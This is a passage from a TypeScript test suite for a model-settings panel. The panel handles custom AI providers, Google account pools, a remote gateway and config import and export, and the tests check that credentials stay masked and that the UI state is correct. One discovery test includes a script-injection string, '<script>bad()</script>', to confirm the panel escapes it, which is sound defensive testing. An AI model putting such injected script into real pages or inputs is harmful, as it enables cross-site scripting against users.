    f.input('agy-fallback-models', 'models/backup, models/local');
    f.input('agy-extra-body', '{"temperature":0.2}');
    f.input('agy-system-prompt', '  Always answer in Turkish.  ');
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        systemPrompt: 'Always answer in Turkish.',
        name: 'models/renamed',
        originalName: 'models/primary',
        externalModelName: 'model-a-v2',
        apiKey: '********',
        customHeaders: { 'X-Workspace': '********' },
        reasoningEffort: 'high',
        thinkingBudget: 2048,
        maxOutputTokens: 8192,
        contextWindow: 128000,
        timeout: 45000,
        maxRetries: 2,
        supportsVision: false,
        rawUrl: true,
        extraBody: { temperature: 0.2 },
        fallbackModels: ['models/backup', 'models/local'],
      }),
    );
    expect(f.document.querySelector('[role="dialog"]')).toBeNull();
    expect(f.document.querySelector('#agy-custom-models-content')!.textContent).toContain('Updated model');
  });

  it('duplicates with copyFrom and never renames the source record', async () => {
    const f = await fixture();
    await f.click('Duplicate');
    await f.click('Save model');
    const call = f.invoke.mock.calls.find(([channel]) => channel === 'storage:save-custom-model');
    expect(call?.[1]).toMatchObject({
      name: 'models/primary-copy',
      copyFrom: 'models/primary',
      apiKey: '********',
      customHeaders: { 'X-Workspace': '********' },
    });
    expect(call?.[1]).not.toHaveProperty('originalName');
    expect(f.getModels().map((value) => value.name)).toEqual(['models/primary', 'models/primary-copy']);
  });

  it('enables and disables a provider group while preserving each saved key', async () => {
    const f = await fixture(undefined, [
      model,
      { ...model, name: 'models/second', externalModelName: 'model-b', enabled: false },
    ]);
    await f.click('Enable group');
    expect(f.getModels().every((value) => value.enabled === true)).toBe(true);
    await f.click('Disable group');
    expect(f.getModels().every((value) => value.enabled === false && value.apiKey === '********')).toBe(true);
    expect(f.document.querySelectorAll('.agy-row[data-enabled="false"]')).toHaveLength(2);
  });

  it('discovers models with the saved identity and adds only selected IDs', async () => {
    const f = await fixture();
    await f.click('Discover models');
    await f.click('Fetch provider models');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:discover-models',
      expect.objectContaining({ name: model.name, apiKey: '********', apiUrl: model.apiUrl }),
    );
    expect(f.document.querySelector('#agy-modal-card script')).toBeNull();
    expect(f.document.querySelector('.agy-discovery')!.textContent).toContain('<script>bad()</script>');
    await f.click('Select all');
    await f.click('Add selected');
    const saves = f.invoke.mock.calls
      .filter(([channel]) => channel === 'storage:save-custom-model')
      .map((call) => call[1] as Record<string, unknown>);
    expect(saves).toHaveLength(2);
    expect(saves.map((value) => value.externalModelName)).toEqual(['model-b', 'model-c']);
    expect(saves.every((value) => value.copyFrom === model.name && !value.originalName)).toBe(true);
  });

  it('configures discovered local servers without requiring a key or nonexistent copy source', async () => {
    const f = await fixture();
    await f.click('Discover local');
    await f.click('Configure');
    f.input('agy-model-id', 'local-model');
    await f.click('Save model');
    const call = f.invoke.mock.calls.find(([channel]) => channel === 'storage:save-custom-model');
    expect(call?.[1]).toMatchObject({ provider: 'ollama', apiKey: 'none', externalModelName: 'local-model' });
    expect(call?.[1]).not.toHaveProperty('copyFrom');
  });

  it('filters hundreds of provider models, retains selection across searches, and imports catalog metadata', async () => {
    const f = await fixture();
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: Array.from({ length: 450 }, (_, i) => ({
        id: `vendor/model-${i}`,
        displayName: `Catalog model ${i}`,
        contextWindow: 65536,
        maxOutputTokens: 4096,
        supportsVision: true,
        supportsThinking: false,
      })),
    });
    await f.click('Discover models');
    await f.click('Fetch provider models');
    const search = f.input('agy-discovery-search', 'model-449');
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(f.document.querySelectorAll('.agy-choice')).toHaveLength(1);
    await f.click('Select filtered');
    search.value = 'model-448';
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(f.document.querySelector('.agy-discovery')!.textContent).toContain('1 selected');
    await f.click('Select filtered');
    search.value = 'missing';
    search.dispatchEvent(new f.dom.window.Event('input', { bubbles: true }));
    expect(f.document.querySelector('.agy-discovery')!.textContent).toContain('No provider models match');
    await f.click('Add selected');
    const saved = f.getModels().filter((value) => value.name !== model.name);
    expect(saved.map((value) => value.externalModelName)).toEqual(['vendor/model-448', 'vendor/model-449']);
    expect(saved[0]).toMatchObject({
      contextWindow: 65536,
      maxOutputTokens: 4096,
      supportsVision: true,
      supportsThinking: false,
    });
  });

  it('keeps explicit limit overrides when importing catalog choices', async () => {
    const f = await fixture();
    f.handlers['storage:discover-models'] = () => ({
      success: true,
      models: [{ id: 'new-model', contextWindow: 32000, maxOutputTokens: 8000, supportsVision: true }],
    });
    await f.click('Discover models');
    f.input('agy-context-window', '16000');
    f.input('agy-max-output', '2048');
    f.input('agy-vision', 'false');
    await f.click('Fetch provider models');
    await f.click('Select all');
    await f.click('Add selected');
    expect(f.getModels().find((value) => value.externalModelName === 'new-model')).toMatchObject({
      contextWindow: 16000,
      maxOutputTokens: 2048,
      supportsVision: false,
    });
  });

  it('uses the redacted export endpoint and imports base64 without parsing it as JSON in the renderer', async () => {
    const f = await fixture();
    await f.click('Export');
    const exported = f.input('agy-config-json');
    expect(exported.value).not.toMatch(/apiKey|customHeaders|\*{8}/);
    expect(exported.readOnly).toBe(true);
    await f.click('Close');
    await f.click('Import');
    const encoded = Buffer.from('{"models":[]}').toString('base64');
    f.input('agy-config-json', encoded);
    await f.click('Import configuration');
    expect(f.invoke).toHaveBeenCalledWith('storage:import-custom-models', encoded);
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Imported 2 models');
  });

  it('shows validation and backend errors, retaining the form so the user can correct it', async () => {
    const f = await fixture();
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    f.input('agy-custom-headers', '{"Authorization":42}');
    await f.click('Save model');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Custom header values must be strings');
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:save-custom-model')).toBe(false);
    f.input('agy-custom-headers', '{}');
    f.handlers['storage:save-custom-model'] = () => ({ success: false, error: 'Configuration is read-only' });
    await f.click('Save model');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Configuration is read-only');
    expect(
      Array.from(f.document.querySelectorAll<HTMLButtonElement>('button')).find(
        (node) => node.textContent === 'Save model',
      )!.disabled,
    ).toBe(false);
  });

  it('keeps remote token masked while saving, testing, importing, and opening a dashboard', async () => {
    const f = await fixture();
    await f.click('Remote gateway');
    expect(f.input('agy-gateway-token').type).toBe('password');
    expect(f.input('agy-gateway-token').value).toBe('********');
    await f.click('Test gateway');
    expect(f.invoke).toHaveBeenCalledWith('storage:test-gateway', {
      url: 'https://gateway.example',
      token: '********',
      dashboardUrl: 'https://dashboard.example',
    });
    await f.click('Import model aliases');
    expect(f.invoke).toHaveBeenCalledWith('storage:save-gateway', expect.objectContaining({ token: '********' }));
    expect(f.invoke).toHaveBeenCalledWith('storage:import-gateway-models');
    await f.click('Open dashboard');
    expect(f.invoke).toHaveBeenCalledWith('storage:open-gateway-dashboard');
    f.handlers['storage:test-gateway'] = () => ({ success: false, error: 'Authentication rejected (HTTP 401)' });
    await f.click('Test gateway');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('HTTP 401');
  });

  it('filters disabled models from picker cache and leaves window.fetch untouched', async () => {
    const f = await fixture(undefined, [
      { ...model, contextWindow: 32000, maxOutputTokens: 2048 },
      {
        ...model,
        name: 'models/disabled',
        displayName: 'Disabled Model',
        externalModelName: 'disabled',
        enabled: false,
      },
    ]);
    await settle();
    expect(f.dom.window.fetch).toBe(f.nativeFetch);
    const cached = JSON.parse(
      f.dom.window.sessionStorage.getItem('agy_custom_models_picker_cache_v1') || '[]',
    ) as Array<{ name: string }>;
    expect(cached.map((entry) => entry.name)).toEqual([model.name]);
  });

  it('edits a Google account pool without revealing persisted secrets', async () => {
    const savedAccount = {
      id: 'saved-account',
      label: 'Personal',
      email: 'personal@example.test',
      refreshToken: '********',
      accessToken: '********',
      clientId: 'desktop.apps.googleusercontent.com',
      clientSecret: '********',
      authMode: 'antigravity',
      cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
      project: 'existing-project',
      enabled: true,
    };
    const f = await fixture(undefined, [
      {
        ...model,
        provider: 'google-cloudcode',
        apiFormat: 'google',
        apiKey: '',
        googleAccounts: [savedAccount],
        googlePool: { strategy: 'quota', maxConcurrency: 3, cooldownMs: 90000 },
      },
    ]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.document.getElementById('agy-google-account-config')!.hidden).toBe(false);
    expect(f.input('agy-api-key').closest('label')!.hidden).toBe(true);
    await f.click('Test account');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-test-account', {
      modelName: model.name,
      accountId: 'saved-account',
    });
    await f.click('Edit account');
    expect(f.input('agy-account-refresh-token').type).toBe('password');
    expect(f.input('agy-account-client-secret').value).toBe('********');
    f.input('agy-account-label', 'Renamed account');
    await f.click('Apply account');
    f.input('agy-google-pool-strategy', 'round-robin');
    f.input('agy-google-project', 'my-project');
    await f.click('Test account');
    expect(f.invoke).toHaveBeenLastCalledWith('storage:google-test-account', {
      modelName: model.name,
      account: expect.objectContaining({ id: 'saved-account', label: 'Renamed account', refreshToken: '********' }),
    });
    await f.click('Test connection');
    expect(f.invoke).toHaveBeenLastCalledWith(
      'storage:test-model-connection',
      expect.objectContaining({
        name: model.name,
        googleAccounts: [expect.objectContaining({ id: 'saved-account', refreshToken: '********' })],
        googleProject: 'my-project',
        googlePool: { strategy: 'round-robin', maxConcurrency: 3, cooldownMs: 90000, nativeFailoverEnabled: false },
      }),
    );
    await f.click('Fetch provider models');
    expect(f.invoke).toHaveBeenLastCalledWith(
      'storage:discover-models',
      expect.objectContaining({
        name: model.name,
        googleAccounts: [expect.objectContaining({ id: 'saved-account', refreshToken: '********' })],
        googleProject: 'my-project',
      }),
    );
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        googleAccounts: [
          expect.objectContaining({
            id: 'saved-account',
            label: 'Renamed account',
            email: 'personal@example.test',
            refreshToken: '********',
            clientSecret: '********',
            authMode: 'antigravity',
            cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
            project: 'existing-project',
          }),
        ],
        googleProject: 'my-project',
        googlePool: { strategy: 'round-robin', maxConcurrency: 3, cooldownMs: 90000, nativeFailoverEnabled: false },
      }),
    );
  });

  it('keeps custom OAuth login available and saves the pending masked account', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    const provider = f.input('agy-provider', 'google-cloudcode');
    provider.dispatchEvent(new f.dom.window.Event('change'));
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:google-login')).toBe(false);
    f.input('agy-google-login-auth-mode', 'custom').dispatchEvent(new f.dom.window.Event('change'));
    expect(f.input('agy-google-login-client-id').closest('label')!.hidden).toBe(false);
    expect(f.input('agy-google-login-client-secret').closest('label')!.hidden).toBe(false);
    f.input('agy-google-login-client-id', 'desktop.apps.googleusercontent.com');
    f.input('agy-google-login-client-secret', 'user-entered-client-secret');
    f.input('agy-google-login-label', 'New account');
    await f.click('Sign in with Google');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-login', {
      authMode: 'custom',
      clientId: 'desktop.apps.googleusercontent.com',
      clientSecret: 'user-entered-client-secret',
      label: 'New account',
    });
    expect(f.input('agy-google-login-client-secret').value).toBe('');
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).toContain('New account');
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).not.toContain('********');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('within 10 minutes');
    f.input('agy-model-id', 'gemini-model');
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        googleAccounts: [
          expect.objectContaining({ id: 'pending-account', refreshToken: '********', accessToken: '********' }),
        ],
      }),
    );
  });

  it('defaults to Antigravity login without client fields and retains the prepared account metadata', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    expect(f.input('agy-google-login-auth-mode').value).toBe('antigravity');
    expect(f.input('agy-google-login-client-id').closest('label')!.hidden).toBe(true);
    expect(f.input('agy-google-login-client-secret').closest('label')!.hidden).toBe(true);
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:google-login')).toBe(false);
    f.input('agy-google-login-label', 'Personal');
    await f.click('Sign in with Google');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-login', { authMode: 'antigravity', label: 'Personal' });
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).toContain('prepared-project');
    await f.click('Edit account');
    f.input('agy-account-label', 'Prepared account');
    await f.click('Apply account');
    f.input('agy-model-id', 'gemini-model');
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        googleAccounts: [
          expect.objectContaining({
            authMode: 'antigravity',
            project: 'prepared-project',
            cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
            refreshToken: '********',
            accessToken: '********',
          }),
        ],
      }),
    );
  });

  it('prepares a saved account explicitly and retains masked credentials and the returned project', async () => {
    const f = await fixture(undefined, [
      {
        ...model,
        provider: 'google-cloudcode',
        googleAccounts: [
          { id: 'saved-account', clientId: 'desktop.apps.googleusercontent.com', refreshToken: '********' },
        ],
      },
    ]);
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:google-account-prepare')).toBe(false);
    await f.click('Prepare account');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-account-prepare', {
      modelName: model.name,
      accountId: 'saved-account',
      allowOnboard: true,
    });
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain('Generation was not tested.');
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).not.toContain('********');
    await f.click('Test account');
    expect(f.invoke).toHaveBeenLastCalledWith('storage:google-test-account', {
      modelName: model.name,
      account: expect.objectContaining({ id: 'saved-account', refreshToken: '********', project: 'prepared-project' }),
    });
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        googleAccounts: [
          expect.objectContaining({
            id: 'saved-account',
            refreshToken: '********',
            project: 'prepared-project',
            cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
          }),
        ],
      }),
    );
  });

  it('imports user-owned account JSON without performing login or quota requests', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    f.input(
      'agy-google-account-json',
      JSON.stringify({
        type: 'authorized_user',
        client_id: 'desktop.apps.googleusercontent.com',
        client_secret: 'entered-secret',
        refresh_token: 'entered-refresh',
        quota_project_id: 'owned-project',
        authMode: 'antigravity',
        cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
      }),
    );
    await f.click('Import accounts');
    expect(f.input('agy-google-account-json').value).toBe('');
    expect(
      f.invoke.mock.calls.some(([channel]) =>
        ['storage:google-login', 'storage:google-test-account', 'storage:google-account-prepare'].includes(channel),
      ),
    ).toBe(false);
    f.input('agy-model-id', '  gemini-model  ');
    await f.click('Save model');
    expect(f.invoke).toHaveBeenCalledWith(
      'storage:save-custom-model',
      expect.objectContaining({
        name: 'models/google-cloudcode/gemini-model',
        googleAccounts: [
          expect.objectContaining({
            clientId: 'desktop.apps.googleusercontent.com',
            refreshToken: 'entered-refresh',
            project: 'owned-project',
            authMode: 'antigravity',
            cloudCodeEndpoint: 'https://cloudcode-pa.googleapis.com',
          }),
        ],
      }),
    );
  });

  it('cancels an unfinished browser login when the model dialog closes', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    let finishLogin!: (value: unknown) => void;
    f.handlers['storage:google-login'] = () => new Promise((resolve) => (finishLogin = resolve));
    f.handlers['storage:google-login-cancel'] = () => {
      finishLogin({ success: false, error: 'Google login cancelled' });
      return { success: true };
    };
    f.input('agy-google-login-client-id', 'desktop.apps.googleusercontent.com');
    await f.click('Sign in with Google');
    await f.click('Close');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-login-cancel');
    expect(f.document.querySelector('[role="dialog"]')).toBeNull();
  });

  it('cancels account preparation when the model dialog closes', async () => {
    const f = await fixture(undefined, [
      {
        ...model,
        provider: 'google-cloudcode',
        googleAccounts: [
          { id: 'saved-account', clientId: 'desktop.apps.googleusercontent.com', refreshToken: '********' },
        ],
      },
    ]);
    let finishPrepare!: (value: unknown) => void;
    f.handlers['storage:google-account-prepare'] = () => new Promise((resolve) => (finishPrepare = resolve));
    f.handlers['storage:google-login-cancel'] = () => {
      finishPrepare({ success: false, error: 'Account preparation cancelled' });
      return { success: true };
    };
    await f.click('Edit', f.document.getElementById('agy-custom-models-content')!);
    await f.click('Prepare account');
    await f.click('Close');
    expect(f.invoke).toHaveBeenCalledWith('storage:google-login-cancel');
    expect(f.document.querySelector('[role="dialog"]')).toBeNull();
  });

  it('ignores a late successful login response after cancellation', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    let finishLogin!: (value: unknown) => void;
    f.handlers['storage:google-login'] = () => new Promise((resolve) => (finishLogin = resolve));
    await f.click('Sign in with Google');
    expect(f.input('agy-google-login-auth-mode').disabled).toBe(true);
    await f.click('Cancel Google login');
    finishLogin({ success: true, account: { id: 'late-account', accessToken: '********' } });
    await settle();
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).toContain(
      'No Google accounts configured.',
    );
    expect(f.input('agy-google-login-auth-mode').disabled).toBe(false);
  });

  it('surfaces an unavailable Antigravity installation without falling back to custom OAuth', async () => {
    const f = await fixture(undefined, []);
    await f.click('Add model');
    f.input('agy-provider', 'google-cloudcode').dispatchEvent(new f.dom.window.Event('change'));
    f.handlers['storage:google-login'] = () => ({
      success: false,
      error: 'No recognized Antigravity installation found.',
    });
    await f.click('Sign in with Google');
    expect(f.document.querySelector('[role="dialog"]')!.textContent).toContain(
      'No recognized Antigravity installation found.',
    );
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:google-login')).toHaveLength(1);
    expect(f.input('agy-google-login-auth-mode').value).toBe('antigravity');
    expect(f.document.getElementById('agy-google-accounts-list')!.textContent).toContain(
      'No Google accounts configured.',
    );
  });

  it.each(['MCP', 'MCP Servers', 'Models & Usage'])(
    'does not interpret chat text %s as a settings heading',
    async (text) => {
      const f = await fixture(
        `<main data-testid="conversation-view"><div data-testid="autoscroll-viewport"><div><div role="article"><p><span>${text}</span></p><h2>${text}</h2></div><div><div><button>Refresh</button><span>Model Context Protocol</span></div></div></div></main></main>`,
      );
      expect(f.document.querySelector('#agy-custom-models-section')).toBeNull();
    },
  );

  it('mounts in the Settings dialog even when the conversation contains MCP first', async () => {
    const f = await fixture(
      '<main data-testid="conversation-view"><div role="article"><span>MCP</span></div></main><div role="dialog" aria-label="Settings"><main class="overflow-y-auto"><div id="model-settings"><h2><span>Models &amp; Usage</span></h2></div></main></div>',
      [model],
      'http://127.0.0.1:54321/c/conversation?settingsOpen=true',
    );
    expect(f.document.querySelector('#model-settings > #agy-custom-models-section')).toBeTruthy();
    expect(f.document.querySelector('[data-testid="conversation-view"] #agy-custom-models-section')).toBeNull();
  });

  it('removes an existing panel moved into the conversation and remounts it in Settings', async () => {
    const f = await fixture(
      '<section id="settings"><h2>Models &amp; Usage</h2></section><main data-testid="conversation-view"></main>',
    );
    f.document
      .querySelector('[data-testid="conversation-view"]')!
      .append(f.document.getElementById('agy-custom-models-section')!);
    await vi.waitFor(() => expect(f.document.querySelector('#settings > #agy-custom-models-section')).toBeTruthy());
    expect(f.document.querySelector('[data-testid="conversation-view"] #agy-custom-models-section')).toBeNull();
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
  });

  it('removes the panel when its settings heading disappears without replacing the parent', async () => {
    const f = await fixture();
    f.document.querySelector('#settings h2')!.textContent = 'Appearance';
    await vi.waitFor(() => expect(f.document.querySelector('#agy-custom-models-section')).toBeNull());
  });

  it('requires a settings surface before accepting a generic Models & Usage heading', async () => {
    const f = await fixture(
      '<main><h2>Models &amp; Usage</h2></main>',
      [model],
      'http://127.0.0.1:54321/c/conversation',
    );
    expect(f.document.querySelector('#agy-custom-models-section')).toBeNull();
  });

  it('removes and restores the panel when the Settings dialog is hidden and shown', async () => {
    const f = await fixture(
      '<div role="dialog" aria-label="Settings"><section><h2>Models &amp; Usage</h2></section></div>',
      [model],
      'http://127.0.0.1:54321/c/conversation',
    );
    const dialog = f.document.querySelector<HTMLElement>('[role="dialog"]')!;
    expect(dialog.querySelector('#agy-custom-models-section')).toBeTruthy();
    dialog.style.display = 'none';
    await vi.waitFor(() => expect(f.document.querySelector('#agy-custom-models-section')).toBeNull());
    dialog.style.display = '';
    await vi.waitFor(() => expect(dialog.querySelector('#agy-custom-models-section')).toBeTruthy());
    expect(f.document.querySelectorAll('#agy-custom-models-section')).toHaveLength(1);
  });
});

describe('Google fleet and native picker search', () => {
  const pool = (name: string, id: string) => ({
    ...model,
    name,
    provider: 'google-cloudcode',
    googleAccounts: [{ id, email: `${id}@example.com`, authMode: 'antigravity' }],
  });
  const member = (document: Document, modelName: string, id?: string) =>
    [...document.querySelectorAll<HTMLElement>('.agy-fleet-pool')].find(
      (node) => node.dataset.modelName === modelName && (!id || node.dataset.accountId === id),
    )!;
  const card = (document: Document, email: string) =>
    [...document.querySelectorAll<HTMLElement>('.agy-fleet-table tbody > tr')].find(
      (node) => node.dataset.accountIdentity === email,
    )!;

  it('keeps quota requests and visible measurements scoped to each project even for matching IDs', async () => {
    const entries = ['one', 'two'].map((name) => ({
      ...pool(`models/${name}`, 'shared'),
      googleAccounts: [
        {
          id: 'shared',
          email: 'shared@example.com',
          project: `project-${name}`,
          authMode: 'antigravity',
        },
      ],
    }));
    const f = await fixture(undefined, entries);
    f.invoke.mockClear();
    f.handlers['storage:google-test-account'] = ({ modelName }) => ({
      success: true,
      quota: {
        email: 'shared@example.com',
        planTier: modelName === entries[0].name ? 'Pro' : undefined,
        buckets: [
          {
            id: 'weekly',
            groupName: 'Gemini Models',
            remainingFraction: modelName === entries[0].name ? 0.8 : 0,
            resetTime: new Date(Date.now() + 7_200_000).toISOString(),
          },
        ],
      },
    });
    await f.click('Refresh quotas');
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:google-test-account')).toHaveLength(2);
    for (const [index, entry] of entries.entries()) {
      const scope = member(f.document, entry.name);
      const progress = scope.querySelector('progress')!;
      expect(progress.value).toBe(index === 0 ? 0.8 : 0);
      expect(progress.hidden).toBe(false);
      expect(progress.style.display).not.toBe('none');
      expect(scope.textContent).toContain(index === 0 ? '80% remaining' : '0% remaining');
      expect(scope.textContent).toContain(`project-${index === 0 ? 'one' : 'two'}`);
      expect(scope.textContent).toContain('Resets in');
    }
    expect(member(f.document, entries[1].name).textContent).not.toContain('Free');
  });

  it('never changes a known account identity using another pool quota response', async () => {
    const entries = ['one', 'two'].map((name) => ({
      ...pool(`models/${name}`, 'shared'),
      googleAccounts: [
        {
          id: 'shared',
          email: `${name}@example.com`,
          authMode: 'antigravity',
        },
      ],
    }));
    const f = await fixture(undefined, entries);
    f.handlers['storage:google-test-account'] = ({ modelName }) => ({
      success: true,
      quota: {
        email: `${modelName.split('/')[1]}@example.com`,
        buckets: [],
      },
    });
    await f.click('Refresh quotas');
    expect(f.document.querySelectorAll('.agy-fleet-card')).toHaveLength(2);
    expect(card(f.document, 'one@example.com')).toBeTruthy();
    expect(card(f.document, 'two@example.com')).toBeTruthy();
    expect(f.invoke).toHaveBeenCalledWith('storage:google-test-account', {
      modelName: 'models/two',
      accountId: 'shared',
    });
  });

  it('keeps a model enabled through its other account and re-enables an empty disabled pool', async () => {
    const entry = {
      ...pool('models/multi', 'first'),
      googleAccounts: [
        { id: 'first', email: 'first@example.com', enabled: true, project: 'one' },
        { id: 'second', email: 'second@example.com', enabled: true, project: 'two' },
      ],
    };
    const f = await fixture(undefined, [entry]);
    await f.click('Disable account', card(f.document, 'first@example.com'));
    expect(f.getModels()[0]).toMatchObject({
      enabled: true,
      googleAccounts: [
        { id: 'first', enabled: false, project: 'one' },
        { id: 'second', enabled: true, project: 'two' },
      ],
    });
    await f.click('Disable account', card(f.document, 'second@example.com'));
    expect(f.getModels()[0].enabled).toBe(false);
    await f.click('Enable account', card(f.document, 'first@example.com'));
    expect(f.getModels()[0].enabled).toBe(true);
    expect((f.getModels()[0].googleAccounts as { enabled: boolean }[])[1].enabled).toBe(false);
  });

  it('edits all verified account labels without copying credentials, projects, IDs or endpoints', async () => {
    const entries = ['one', 'two', 'three'].map((name, index) => ({
      ...pool(`models/${name}`, index === 2 ? 'different-id' : 'shared-id'),
      googleAccounts: [
        {
          id: index === 2 ? 'different-id' : 'shared-id',
          email: 'shared@example.com',
          label: name,
          project: `project-${name}`,
          cloudCodeEndpoint: `https://${name}.example`,
          clientId: `client-${name}`,
          refreshToken: `refresh-${name}`,
          accessToken: `access-${name}`,
          enabled: index !== 1,
        },
      ],
    }));
    const f = await fixture(undefined, entries);
    await f.click('Edit label', card(f.document, 'shared@example.com'));
    f.input('agy-fleet-account-label', 'New label');
    await f.click('Save account label', f.document.querySelector('[role="dialog"]')!);
    expect(f.getModels()).toEqual(
      entries.map((entry) => ({
        ...entry,
        googleAccounts: entry.googleAccounts.map((account) => ({ ...account, label: 'New label' })),
      })),
    );
    expect(card(f.document, 'shared@example.com').textContent).toContain('New label');
  });

  it('detaches the selected account memberships without deleting model definitions or other accounts', async () => {
    const entries = [
      {
        ...pool('models/one', 'first'),
        googleAccounts: [
          { id: 'first', email: 'shared@example.com' },
          { id: 'same-email-second', email: 'shared@example.com' },
          { id: 'standby', email: 'standby@example.com' },
        ],
      },
      { ...pool('models/two', 'last'), googleAccounts: [{ id: 'last', email: 'shared@example.com' }] },
    ];
    const f = await fixture(undefined, entries);
    await f.click('Remove from fleet', card(f.document, 'shared@example.com'));
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:google-remove-account')).toHaveLength(0);
    await f.click('Remove from all pools', f.document.querySelector('[role="dialog"]')!);
    expect(f.getModels()).toHaveLength(2);
    expect(f.getModels()[0]).toMatchObject({
      enabled: true,
      googleAccounts: [{ id: 'standby', email: 'standby@example.com' }],
    });
    expect(f.getModels()[1]).toMatchObject({ enabled: false, googleAccounts: [] });
    expect(f.invoke.mock.calls.some(([channel]) => channel === 'storage:delete-custom-model')).toBe(false);
  });

  it('reflects stored preference after A to B to A and clears it explicitly', async () => {
    const entry = {
      ...pool('models/preferred "quoted"', 'first'),
      googlePool: { preferredAccountId: 'first' },
      googleAccounts: [
        { id: 'first', email: 'first@example.com' },
        { id: 'second', email: 'second@example.com' },
      ],
    };
    const f = await fixture(undefined, [entry]);
    await f.click('Use preferred', member(f.document, entry.name, 'second'));
    expect(f.document.getElementById('agy-apply-notice')?.dataset.scope).toBe('next-request');
    await f.click('Use preferred', member(f.document, entry.name, 'first'));
    expect(member(f.document, entry.name, 'first').querySelector('.agy-pool-badge')!.textContent).toBe('Preferred');
    expect(member(f.document, entry.name, 'second').querySelector('.agy-pool-badge')!.textContent).toBe('Automatic');
    expect(f.getModels()[0].googlePool).toMatchObject({ preferredAccountId: 'first' });
    await f.click('Automatic', member(f.document, entry.name, 'first'));
    expect(f.invoke).toHaveBeenCalledWith('storage:google-select-account', { modelName: entry.name });
    expect((f.getModels()[0].googlePool as { preferredAccountId?: string }).preferredAccountId).toBeUndefined();
    expect(member(f.document, entry.name, 'first').querySelector('.agy-pool-badge')!.textContent).toBe('Automatic');
  });

  it('restores persisted state after a failed account mutation and keeps the error visible', async () => {
    const f = await fixture(undefined, [pool('models/failure', 'first')]);
    f.handlers['storage:save-custom-model'] = () => ({ success: false, error: 'Storage unavailable' });
    await f.click('Disable account');
    expect(f.getModels()[0].enabled).toBe(true);
    expect(card(f.document, 'first@example.com').textContent).toContain('Disable account');
    expect(f.document.getElementById('agy-google-account-pool-section')!.textContent).toContain('Storage unavailable');
  });

  it('blocks stale model, group and editor actions until a fleet save and reload finish', async () => {
    const entry = {
      ...pool('models/race', 'first'),
      googleAccounts: [
        { id: 'first', email: 'first@example.com', enabled: true },
        { id: 'standby', email: 'standby@example.com', enabled: true },
      ],
    };
    const f = await fixture(undefined, [entry]);
    const content = f.document.getElementById('agy-custom-models-content')!;
    const controls = [...content.querySelectorAll<HTMLButtonElement>('button')];
    const modelDisable = controls.find((button) => button.textContent === 'Disable')!;
    const groupDisable = controls.find((button) => button.textContent === 'Disable group')!;
    const edit = controls.find((button) => button.textContent === 'Edit')!;
    const save = f.handlers['storage:save-custom-model'];
    let finishSave!: () => void;
    f.handlers['storage:save-custom-model'] = (record) => {
      const result = save(record); // The main process has saved, but its reply is still pending.
      return new Promise((resolve) => {
        finishSave = () => resolve(result);
      });
    };
    await f.click('Disable account', card(f.document, 'first@example.com'));
    for (const control of [modelDisable, groupDisable, edit]) {
      expect(control.disabled).toBe(true);
      control.click();
    }
    expect(f.document.querySelector('[role="dialog"]')).toBeNull();
    expect(f.invoke.mock.calls.filter(([channel]) => channel === 'storage:save-custom-model')).toHaveLength(1);
    expect(f.getModels()[0]).toMatchObject({
      enabled: true,
      googleAccounts: [
        { id: 'first', enabled: false },
        { id: 'standby', enabled: true },
      ],
    });

    const read = f.handlers['storage:get-custom-models'];
    let finishReload!: () => void;
